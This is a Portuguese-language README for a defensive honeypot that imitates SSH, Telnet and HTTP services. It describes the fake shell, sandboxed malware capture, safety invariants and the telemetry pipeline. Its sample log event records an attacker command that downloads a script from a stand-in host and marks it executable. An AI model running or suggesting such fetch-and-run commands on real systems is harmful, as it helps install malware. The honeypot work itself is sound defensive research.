# Arapuca

Um honeypot SSH, Telnet e HTTP de média interação em C++20. Ele roda num endereço
público, deixa atacantes entrarem com credenciais fracas, registra tudo o que
eles fazem, captura o que tentam baixar, e manda tudo para o New Relic, onde
os dashboards e alertas são provisionados como código.

**Ele nunca executa nada que o atacante envia.** Toda resposta do shell é
fabricada ou lida de um sistema de arquivos em memória, e o CI quebra o build
se qualquer primitiva de criação de processo aparecer no código fonte.

[Read in English](README.md)

---

## Demonstração

[Abra o mapa público](https://carloszambonii.github.io/arapuca/) para ver a
telemetria agregada e o horário da última exportação. O fluxo vai da sessão
simulada ao registro JSONL, passa pelo New Relic e chega ao mapa. O contêiner
roda sem privilégios e o VirusTotal recebe somente consultas de hash.

Para reproduzir o fluxo de coleta com dados sintéticos, siga
[Rodando localmente](#rodando-localmente), abra uma sessão SSH de teste e
execute `uname -m`. Confira o evento resultante em `var/events.jsonl`.

## O que ele faz

**Um servidor SSH falso** que aceita apenas credenciais de uma lista das fracas
que atacantes reais tentam, e registra cada tentativa, tendo ela funcionado ou
não. A sessão que entra cai num shell falso com mais de quarenta comandos sobre
um sistema de arquivos fabricado: um servidor Ubuntu meio abandonado, com
usuários plausíveis, uma aplicação em produção e credenciais que valem a pena
roubar. O shell interpreta o POSIX sh que os bots usam para distinguir uma
máquina real de uma isca (variáveis, `$((...))`, `$(...)`, pipes,
redirecionamentos, laços, funções, here documents) e dá as mesmas respostas do
bash, conferidas caso a caso contra o bash real na suíte de testes. Tudo isso
dentro da simulação: um nome de comando só chega a um handler fabricado. As
ferramentas de texto pelas quais os scripts passam a saída respondem como no
Ubuntu 22.04: awk (mawk), sed, grep, cut, sort, uniq, tr, wc, seq, base64, expr
e xargs, entre outras, com expressões regulares num motor de tempo linear, para
que um padrão hostil não trave o sensor.

**Um servidor HTTP falso** com um painel de administração genérico nos quinze
caminhos que os scanners realmente pedem, e arquivos isca em `/.env`,
`/.git/config`, `/backup.sql`, `/wp-config.php` e outros. O que o atacante
levar desses arquivos é fabricado e não abre nada.

**Um servidor Telnet falso** na porta 23, onde botnets de IoT como a Mirai
procuram um dispositivo BusyBox, não um servidor. Ele responde como um: as
credenciais de fábrica que esses bots jogam, o teste `/bin/busybox <applet>`
com que fazem fingerprint, um `uname` ARM e um shell BusyBox ash. O sensor
registra pedidos de FTP e TFTP. A captura baixa amostras via HTTP e HTTPS.

**Captura de malware.** Quando o atacante digita `wget` ou `curl` no shell
falso, a URL é buscada numa thread separada, com timeouts rígidos, limite de
tamanho, e uma política de endereço que recusa faixas privadas e o serviço de
metadados da nuvem. A amostra vai para quarentena como `<sha256>.zip`,
cifrada, somente leitura, nunca executada, e só o hash dela é consultado no
VirusTotal. O sensor nunca envia o arquivo para lugar nenhum;
[`tools/azul_sync.py`](#azul) pode copiá-lo para uma instância privada do Azul
a partir da máquina do próprio operador.

**Enriquecimento.** GeoIP, mapeamento MITRE ATT&CK a partir de regras em YAML,
e um classificador que decide se a sessão é bot ou provável humano pelo ritmo
da digitação.

## Casa Viva: uma persona que vive no tempo

Os três serviços são uma máquina com memória, não três scripts. Cada
sensor apresenta uma persona: machine-id, endereços MAC, segredos
isca e contadores do server-status vêm da configuração dele, e o
estado que deve andar com o relógio anda. Época de boot, uptime,
load averages, o contador de acessos HTTP, os últimos logins SSH e
um punhado curado de arquivos em `/tmp` persistem em
`persona-state.txt` ao lado da chave de host SSH (modo 0600,
escrito por rename), então um restart não reinicia a história e uma
marca deixada em `/tmp` continua lá no próximo login. Conteúdo
lembrado é só dado: volta para o filesystem falso e nunca é
executado.

O shell responde às sondas que os bots usam para distinguir uma
máquina real de uma isca: `find`, `ping`, `stat` e `file` funcionam
no host SSH (o ping é encenado, os vizinhos da história respondem e
nenhum socket é aberto), o `sudo` segue o grupo sudo com o prompt
de senha antes de o comando rodar, e `/etc/shadow` e `/root`
continuam fechados para não-root em toda ferramenta que lê arquivo.
No fio, o serviço SSH apresenta as listas de algoritmos e a ordem
do OpenSSH 8.9 no Ubuntu 22.04, com chaves de host RSA e ECDSA ao
lado da ed25519; por baixo continua sendo libssh, um limite
conhecido, não uma promessa de identidade byte a byte. Logins que
falham e respostas de comando carregam atrasos pequenos e
limitados, nas faixas que os programas reais mostram, diferentes
por persona, para as duas personas não dividirem uma única
assinatura de latência.

As sessões também recebem o rótulo `agent_compatible` quando o
formato delas (pausas deliberadas, comandos longos ou narrados, sem
edição de linha) é compatível com um agente LLM dirigindo o shell.
Compatível, não detectado: uma pessoa colando comandos longos num
ritmo deliberado pode ganhar o rótulo, e ele é uma dica de triagem
ao lado da classificação bot ou humano, nunca no lugar dela.

O sensor público é uma vitrine (showcase): declarado, linkado da
página do projeto, vestindo de propósito a identidade publicada
neste repositório. Um segundo sensor rodando para coletar não pode
vestir o mesmo rosto, então gera os próprios valores de persona e
mantém a configuração preenchida fora do git.
[`docs/SHOWCASE-AND-COLLECTION.md`](docs/SHOWCASE-AND-COLLECTION.md)
é o checklist, e o daemon recusa subir com os valores de persona de
exemplo do template de coleta.

## Arquitetura

No Telnet, o Arapuca simula uma câmera embarcada com BusyBox ash. Cada sessão tem uma tabela de processos, um `/proc` e um estado de rede simulados.

```mermaid
flowchart TB
    A["Atacante"]

    subgraph VPS["Instância Oracle Cloud Always Free"]
        subgraph C["Container: sem root, read-only, sem capabilities"]
            SSH["Honeypot SSH<br/>libssh, porta 2222"]
            TEL["Honeypot Telnet<br/>persona BusyBox, porta 2323"]
            HTTP["Honeypot HTTP<br/>cpp-httplib, porta 8080"]
            SHELL["Shell falso<br/>sistema de arquivos virtual<br/>40+ comandos"]
            CAP["Worker de captura<br/>download isolado<br/>quarentena"]
            ENR["Enriquecimento<br/>GeoIP, ATT&CK<br/>classificador"]
            BUS["Bus de eventos limitado"]
            SINK["events.jsonl<br/>um objeto JSON por linha"]
        end
        NRA["New Relic<br/>Infrastructure Agent"]
        LR["logrotate"]
    end

    VT["VirusTotal<br/>só consulta de hash"]
    NR["New Relic<br/>logs, dashboards, alertas"]
    GH["GitHub Actions<br/>NerdGraph"]
    OUT["iocs/ e reports/"]

    A -->|"porta 22"| SSH
    A -->|"porta 23"| TEL
    A -->|"portas 80 e 8080"| HTTP
    SSH --> SHELL
    TEL --> SHELL
    SHELL -.->|"URL vista, nunca baixada aqui"| CAP
    CAP -->|"só o sha256"| VT
    SSH --> ENR
    TEL --> ENR
    HTTP --> ENR
    CAP --> ENR
    ENR -->|"cada serviço enriquece antes de publicar"| BUS
    BUS -->|"uma thread de escrita"| SINK
    SINK --> NRA --> NR
    SINK --> LR
    NR --> GH --> OUT
```

## Invariantes de segurança

Estas são propriedades que o projeto sustenta, não intenções. Cada uma tem
teste, e várias são garantidas pela estrutura do código, não por revisão.

| | Invariante | Como se sustenta |
|---|---|---|
| S1 | Entrada do atacante nunca é executada | Nenhum `system`, `exec*`, `popen`, `fork` ou `wordexp` em `src/` ou `include/`, nem entre os símbolos importados pelo daemon. Uma checagem no CI quebra o build se aparecer. O interpretador do shell avalia scripts só contra handlers fabricados e o sistema de arquivos em memória |
| S2 | Todo buffer controlado pelo atacante tem limite | Todos os limites num único cabeçalho, aplicados antes de alocar. O interpretador tem limite de trabalho, de tempo por linha e por sessão, de profundidade e de memória, com um orçamento para o processo inteiro e um teto de execuções simultâneas. Com fuzzing |
| S3 | Amostras nunca são executáveis | Gravadas com modo `0400`, e o volume da quarentena é `noexec` |
| S4 | O sensor nunca envia uma amostra | O cliente do VirusTotal não tem função de upload, e não dá para adicionar uma sem mudar a interface. A sincronização opcional com o Azul roda fora do sensor: ela puxa os arquivos cifrados por SSH e manda só para uma instância privada |
| S5 | O processo não é privilegiado | uid 10001, portas altas, e o host mapeia a 22, a 23 e a 80 nelas |
| S6 | O sshd real sai da porta 22 antes dela ser exposta | O cloud-init move no primeiro boot, o Ansible se recusa a rodar se ainda estiver lá, e o Terraform mantém a 22 fechada até o container subir |
| S7 | Segredos nunca chegam ao repositório | Só variáveis de ambiente, com `.env.example` e uma checagem no CI contra endereço público commitado |
| S8 | O atacante não consegue encher o disco | Teto de bytes e de arquivos na quarentena, com remoção do mais antigo, mais logrotate |
| S9 | O honeypot não pode ser apontado para endereços internos ou de metadados | O endereço resolvido é checado imediatamente antes de cada conexão, e em cada redirecionamento |
| S10 | Nenhum canal alcança algo real | Encaminhamento de porta, X11, agent forwarding e todo subsistema, inclusive SFTP, são recusados e registrados |

## Rodando localmente

Ubuntu 24.04, ou qualquer coisa com as mesmas bibliotecas. É a única base
suportada, no CI, no container e na VPS.

```bash
sudo apt-get install -y --no-install-recommends \
    build-essential cmake ninja-build pkg-config \
    libssl-dev libcurl4-openssl-dev \
    libssh-dev libyaml-cpp-dev libmaxminddb-dev

cmake --preset dev
cmake --build --preset dev
ctest --preset dev

./build/dev/src/arapucad --config config/arapuca.dev.yaml
```

A configuração de desenvolvimento mantém tudo que é escrito dentro de `./var`
e usa portas não privilegiadas, então não precisa preparar nada e a limpeza é
apagar essa pasta.

Depois, de outro terminal:

```bash
ssh -p 2222 root@127.0.0.1            # senha 123456
curl http://127.0.0.1:8080/.env
tail -f var/events.jsonl | jq .
```

Existe também um contêiner, construído para amd64 e arm64 e assinado com
cosign na publicação. Verifique antes de rodar, porque a graça da coisa é
justamente que ela fica onde atacantes alcançam:

```bash
cosign verify ghcr.io/carloszambonii/arapuca:latest \
  --certificate-identity-regexp '^https://github\.com/CarlosZambonii/arapuca/\.github/workflows/docker\.yml@refs/heads/main$' \
  --certificate-oidc-issuer https://token.actions.githubusercontent.com
```

## Fazendo o deploy

```bash
# 1. Rede e instância. As portas 22 e 80 ficam fechadas.
cd deploy/terraform/oci
cp terraform.tfvars.example terraform.tfvars   # preencha
terraform init && terraform apply

# 2. Endurece o host e sobe o honeypot.
terraform output -raw ansible_inventory > ../../ansible/inventory/hosts.yml
cd ../../ansible
ansible-galaxy collection install -r requirements.yml
export NEW_RELIC_LICENSE_KEY=...
ansible-playbook -i inventory/hosts.yml site.yml

# A chave do New Relic vem do ambiente, nunca da linha de comando, onde
# ficaria no histórico do shell e em cada listagem de `ps`. A chave do
# VirusTotal é nula por padrão, o que mantém a instalada; para definir uma
# nova, ponha `virustotal_api_key: ...` num `secrets.yaml` local (ignorado
# pelo git) e passe `-e @secrets.yaml`.

# 3. Só agora abre as portas do honeypot. Isto abre 22, 23, 80 e 8080: SSH na
#    22, o honeypot Telnet na 23, e o honeypot HTTP na 80 e na 8080, a porta
#    alt-HTTP que muitos scanners varrem no lugar da 80.
cd ../terraform/oci
terraform apply -var expose_honeypot_ports=true

# 4. Dashboards e alertas.
cd ../newrelic
terraform init && terraform apply -var "api_key=$NEW_RELIC_API_KEY"
```

O passo 3 é separado de propósito. Abrir a porta 22 antes do honeypot estar
escutando exporia o sshd real, e o playbook do Ansible se recusa a rodar se
detectar que ele ainda está lá.

O `docs/DEPLOYMENT.md` tem os modos de falha, inclusive como diagnosticar uma
instância que você não consegue alcançar.

## Saída

Um objeto JSON por linha, documentado campo a campo em
[`docs/EVENT_SCHEMA.md`](docs/EVENT_SCHEMA.md):

```json
{"schema_version":1,"event_id":"01JBQ3...","event_type":"ssh.command",
 "timestamp":"2026-11-02T14:31:07.482Z","service":"ssh","sensor":"arapuca-sa-saopaulo-1",
 "src_ip":"203.0.113.45","src_port":51234,"dst_port":2222,"session_id":"01JBQ3...",
 "geo":{"country_iso":"CN","country":"China","city":"Hangzhou","asn":37963,
        "as_org":"Alibaba"},
 "mitre":{"technique_id":"T1105","technique":"Ingress Tool Transfer",
          "tactic":"Command and Control"},
 "command":"cd /tmp; wget http://198.51.100.9/bot.sh; chmod +x bot.sh",
 "command_argv0":"cd","seq":4,"since_prev_ms":11,"response_bytes":214,
 "stderr_bytes":0,"status":0,"segments":3,"unknown":false}
```

### Dashboards

<!-- Os prints entram aqui, capturados do real e com a janela de tempo dita
     na legenda. Nada de imagem inventada: um dashboard com números
     fabricados representaria mal o que o projeto produz. -->

Dois dashboards e uma política de alertas com oito condições, definidos em
[`deploy/terraform/newrelic/`](deploy/terraform/newrelic/) e criados por
`terraform apply`, nunca na mão pelo console.

**Arapuca, overview**: eventos e atacantes únicos em 24 horas, logins que
funcionaram, amostras capturadas, ataques por hora e por serviço, sessões
separadas entre bot e humano, países e redes de origem, as senhas e os
usuários tentados e os pares que deram certo, comandos digitados, técnicas e
táticas ATT&CK, caminhos pedidos por HTTP, arquivos isca levados, amostras
capturadas com o veredito do VirusTotal, downloads recusados pela política de
endereços e pedidos de canal recusados.

**Arapuca, sessions**: as sessões mais longas, as que o classificador lê como
humanas, a transcrição dos comandos da mais recente para a mais antiga, o
ritmo de digitação como intervalo mediano entre comandos, comandos nunca
vistos antes, e a saúde do próprio honeypot.

As capturas de tela estão ausentes de propósito, em vez de inventadas: um
dashboard com números fabricados representaria mal o que o projeto produz, que
é justamente o que uma peça de portfólio não pode fazer. Elas vão para
[`docs/images/`](docs/images/README.md), capturadas do real e com a janela de
tempo que cobrem dita na legenda.

### Mapa ao vivo

A página está em inglês e português, com um seletor no cabeçalho. Na
primeira visita ela segue o idioma do navegador e depois lembra a escolha.
Os nomes dos países vêm do `Intl.DisplayNames` do próprio navegador, então
leem naturalmente nos dois idiomas sem enviar tabela nenhuma.

O mapa tem zoom: a roda do mouse, um gesto de pinça ou o controle no canto
aproximam o mapa, não a página, o arrasto move, e o teclado funciona quando
ele está em foco. Abaixo dele, quando uma sessão capturada tem o que mostrar,
um terminal reproduz os comandos de um atacante com os intervalos que ele
realmente deixou entre eles, que é o `since_prev_ms` que o classificador lê
para distinguir um bot de uma mão. A prévia do link é `web/og.png`, gerada a
partir de [`web/card.html`](web/card.html) por `scripts/render_social_card.sh` a cada deploy; a cópia commitada é o
fallback, atualizado à mão depois de mudar o card:
`./scripts/render_social_card.sh`.

A pasta [`web/`](web/) é uma página pública que mostra de onde vêm os ataques,
publicada no GitHub Pages. Ela existe para o honeypot poder ser compartilhado com
quem não tem conta no New Relic, e para quem ler sobre ele poder tentar entrar
e ver o próprio país aparecer.

A chave do New Relic nunca chega ao navegador. Um job agendado roda o
`tools/live_export.py` e commita o `web/data/live.json`; o workflow do
Pages publica quando esse job termina (um push feito com o token do
workflow não dispara outros workflows, então o deploy depende do job,
não do push), e a chave vive só nos secrets do GitHub.

O que a página publica é deliberadamente mais grosso que o feed de IoCs: os
endereços de origem aparecem com a parte de host mascarada, porque o atacante
precisa reconhecer a própria tentativa enquanto quem divide um endereço
compartilhado não é nomeado.

Os exports agendados leem a configuração de secrets e variáveis do
repositório, que um fork não herda; crie-os antes de habilitar os
workflows, ou os exports rodam sem eles:

```bash
gh secret set NEW_RELIC_ACCOUNT_ID
gh secret set NEW_RELIC_API_KEY
# Os endereços do próprio operador, separados por vírgula, fora do feed,
# da página e do relatório. Um secret: a lista nomeia o caminho de acesso.
gh secret set ARAPUCA_EXCLUDED_SOURCES
# A deploy key de escrita com que os jobs agendados dão push na main; como
# criar está em docs/REPOSITORY-PROTECTION.md.
gh secret set DATA_PUSH_KEY < data_push_key
gh variable set NEW_RELIC_REGION --body US
gh variable set ARAPUCA_SENSOR_NAME --body arapuca-sa-saopaulo-1
# Nomes antigos do sensor, separados por vírgula, se ele foi renomeado.
gh variable set ARAPUCA_SENSOR_ALIASES --body "<nome-antigo>"
gh variable set ARAPUCA_SENSOR_LOCATION --body "<lat>,<lon>,<cidade>,<país>"
# Quando a coleta realmente começou, ISO 8601; sem isso a página data a
# coleta pelo evento retido mais antigo e diz "pelo menos".
gh variable set ARAPUCA_COLLECTING_SINCE --body "2026-11-03T00:00:00Z"
gh variable set ARAPUCA_PUBLIC_HOST --body "<host público>"
```

Sem `ARAPUCA_EXCLUDED_SOURCES`, ninguém é excluído, e os testes do
próprio operador são publicados como ataques até ele ser definido.

### Feed de IoCs

A pasta [`iocs/`](iocs/) é regerada diariamente e a [`reports/`](reports/)
semanalmente, ambas a partir da telemetria do próprio sensor. Leia as
ressalvas em [`iocs/README.md`](iocs/README.md) antes de usar os endereços
para qualquer coisa: são observações com data, não uma lista de bloqueio.


### Azul

O [Azul](https://github.com/AustralianCyberSecurityCentre/azul-dispatcher) é
a plataforma de análise de malware do Australian Cyber Security Centre.
[`tools/azul_sync.py`](tools/azul_sync.py) leva as amostras do sensor até
ele, a partir da máquina que roda o Azul, nunca a partir do sensor:

```bash
pip install --require-hashes -r tools/requirements-azul.lock
export ARAPUCA_QUARANTINE_PASSWORD=...   # se o sensor recebeu uma
python tools/azul_sync.py sync --host ubuntu@<vps> --dispatcher http://127.0.0.1:8111
```

`pull` copia os arquivos cifrados e os sidecars da VPS com rsync por SSH
(`sudo` do lado remoto, porque a quarentena é só do root). `push` abre cada
arquivo na memória, confere os bytes com o hash do arquivo, envia ao
dispatcher como fonte `arapuca` e publica um evento binário `sourced` com o
sensor, a sessão, a URL do download e a hora da captura. O endereço do
atacante não é enviado. Um arquivo de estado na pasta local registra o que
cada dispatcher recebeu, e cada envio é registrado num journal antes de
acontecer, então uma nova rodada não manda nada duas vezes: uma rodada que
morre depois que o dispatcher aceitou uma amostra é registrada a partir do
journal, e uma que morre depois do upload reposta só o evento idêntico. O
único resíduo é um evento cuja confirmação se perdeu no caminho; se o Azul
aceitou a primeira cópia não dá para saber daqui sem uma chave de
idempotência do lado do servidor, então essa duplicata, se acontecer, é do
Azul para deduplicar pelo hash. Um Azul diferente recebe tudo. Depois de
reconstruir o Azul no mesmo endereço, rode `push --resend`. O dispatcher é
acessado sem proxy nem credenciais do ambiente e sem seguir redirects, e
`http://` puro é recusado fora do loopback desta máquina
(`--allow-plain-http` libera isso numa rede de confiança). Um arquivo que
falha por conta própria (não abre, hash ou sidecar errado) em três rodadas
seguidas vai para `.azul-dead-letter.json` e deixa de falhar a rodada; o
mesmo vale para uma amostra que o dispatcher recusa por ela mesma (413,
422), com o status registrado. `push --retry-dead` tenta essas de novo
depois que a causa é corrigida. Uma recusa da rodada em si (401, 403, 404:
credenciais ou endpoint) aborta o push na primeira amostra e não separa
nada. Outras falhas de entrega nunca vão para lá; três seguidas, um
dispatcher inacessível, uma resposta que não prova a recusa ou o prazo da
rodada encerram o push. Unidades systemd de exemplo em `deploy/systemd/`
rodam a sincronização de hora em hora; nada é agendado até o operador
instalá-las.

`prune` apaga as cópias locais das amostras que o dispatcher já tem e que
foram capturadas e enviadas há mais de `--older-than-days` dias (30 por
padrão, no mínimo 1; `--dry-run` só lista) e, passada a mesma idade,
arquivos recusados por sidecar quebrado e sidecars órfãos. Uma amostra
válida ainda não enviada nunca é apagada. As amostras enviadas que ele
apaga ficam registradas em `.azul-pruned.json` sob aquele dispatcher, e
o `pull` para o mesmo dispatcher (o `--dispatcher` dele, por padrão o
de loopback) deixa essas na VPS em vez de copiá-las de volta, enquanto
um pull para um Azul diferente as traz de volta para serem enviadas
para lá; um arquivo nunca enviado não é
registrado, então um cujo sidecar for reparado na VPS pode voltar. Um
arquivo de estado ilegível interrompe a rodada em vez de ser tratado como
vazio, e o mesmo vale para uma pasta local inexistente; um arquivo cujo
sidecar não pode ser lido faz a rodada sair com código 1. O dispatcher
precisa ter a fonte `arapuca` configurada (`DP__EVENTS__SOURCES`).
O teste de contrato contra um dispatcher real
(`tools/tests/test_azul_contract.py`) é rodado pelo operador contra um
Azul descartável, não faz parte do CI: nenhum Azul roda lá, e o teste
prova só o upload e os contadores de aceitação do evento, sem ler o
evento de volta, já que nenhum endpoint de leitura é assumido.

## Organização do projeto

```
include/arapuca/  src/        cabeçalhos públicos e implementação
  core/                       configuração, eventos, bus, sink JSONL, limites
  enrich/                     GeoIP, mapeamento ATT&CK, classificador
  ssh/                        servidor libssh, shell falso, filesystem virtual
  telnet/                     servidor Telnet, câmera BusyBox, shell falso
  http/                       painel admin, iscas, registro de requisições
  capture/                    política de endereço, download, quarentena, VirusTotal
config/                       credenciais, filesystem, regras ATT&CK, iscas
  telnet_credentials.yaml     logins do Telnet: padrões de fábrica da tabela do Mirai
  telnet_filesystem.yaml      filesystem do Telnet: câmera XiongMai, applets BusyBox
deploy/                       Dockerfile, compose, cloud-init, Terraform, Ansible
tools/                        exportação NerdGraph e geração de relatório
tests/                        unitários, integração e alvos de fuzzing
docs/                         schema de eventos, deploy, dependências
```

## Critérios de qualidade

Para rodar localmente o portão local, a maior parte do que o CI
roda, num comando só. CodeQL, o build do contêiner e a checagem da
imagem assinada ficam no CI, onde estão o registry e a identidade
OIDC:

```bash
./scripts/verify.sh          # formatação, os dois tipos de build, sanitizers, clang-tidy
./scripts/verify.sh quick    # formatação, build debug e testes
./scripts/coverage.sh        # cobertura de linha e de ramo, com relatório HTML
```

O build release não é opcional. O GCC habilita análises sob otimização que
não consegue fazer com `-O0`, e um aviso que só aparece em release chegou ao
CI uma vez porque o portão local só construía o preset de debug.

Toda mudança passa por: GCC e Clang em x86_64 e arm64, AddressSanitizer e
UndefinedBehaviorSanitizer com detecção de vazamento, ThreadSanitizer,
clang-tidy com zero achados e perfil voltado a segurança, clang-format,
CodeQL com as consultas de segurança estendidas, dezoito alvos libFuzzer por
sessenta segundos cada, cobertura contra um piso, `ruff` e `mypy --strict`
no Python de `tools/`, um scan Trivy na imagem do contêiner, uma checagem de
que nenhuma primitiva de criação de processo existe, e uma checagem de que
nenhum endereço público foi commitado.

O ThreadSanitizer está aí porque o daemon é multithread de ponta a ponta: um
laço de accept por serviço, um worker de captura, um barramento limitado e um
sink compartilhado entre eles. O AddressSanitizer não enxerga corrida de dados
entre nenhum desses.

De madrugada, cada alvo de fuzzing roda dez minutos contra um corpus que se
acumula entre execuções, que é um exercício diferente do teste de sessenta
segundos no pull request: um pega regressão, o outro acha coisa nova.

Os testes de integração usam um cliente SSH real e um cliente HTTP real contra
servidores reais, porque uma política de canal pode estar certa no teste
unitário e errada no fio.

## Contribuindo e reportando

O [`CONTRIBUTING.md`](CONTRIBUTING.md) tem os portões e as convenções. O
[`SECURITY.md`](SECURITY.md) diz o que conta como vulnerabilidade aqui, que é
mais estreito do que parece: entrar com uma senha fraca é o convite, não um
achado. O [`CHANGELOG.md`](CHANGELOG.md) registra o que mudou entre as
versões.

## Aviso legal e ético

A Arapuca registra apenas o que é enviado voluntariamente por quem se conecta
a ela. Ela não ataca nada, não varre nada e não revida nada.

Antes de rodar uma:

* **Rode numa infraestrutura que seja sua.** Um honeypot na rede dos outros é
  problema dos outros.
* **Entenda a legislação local** sobre gravar conexões e sobre publicar o que
  você gravou. Dados de endereço podem ser dado pessoal onde você mora.
* **A quarentena guarda malware de verdade.** Trate aquele diretório de
  acordo, e não copie amostra para uma máquina de que você gosta.
* **Os indicadores publicados nomeiam endereços reais.** Endereços são
  reaproveitados, e o CGNAT faz um endereço representar milhares de pessoas.
  São evidência para correlacionar, não lista de bloqueio.

## Atribuição

A geolocalização de IP usa as bases Lite do [DB-IP](https://db-ip.com) (City e
ASN), sob licença [CC BY 4.0](https://creativecommons.org/licenses/by/4.0/). As
bases são baixadas no momento do deploy e atualizadas por mês; elas não são
redistribuídas neste repositório nem na imagem do contêiner. O GeoLite2 da
MaxMind continua suportado como alternativa quando há uma chave de licença
configurada.

## Licença

MIT, veja [LICENSE](LICENSE). A licença cobre o código deste projeto, não as
bases de geolocalização acima, que mantêm os termos delas.
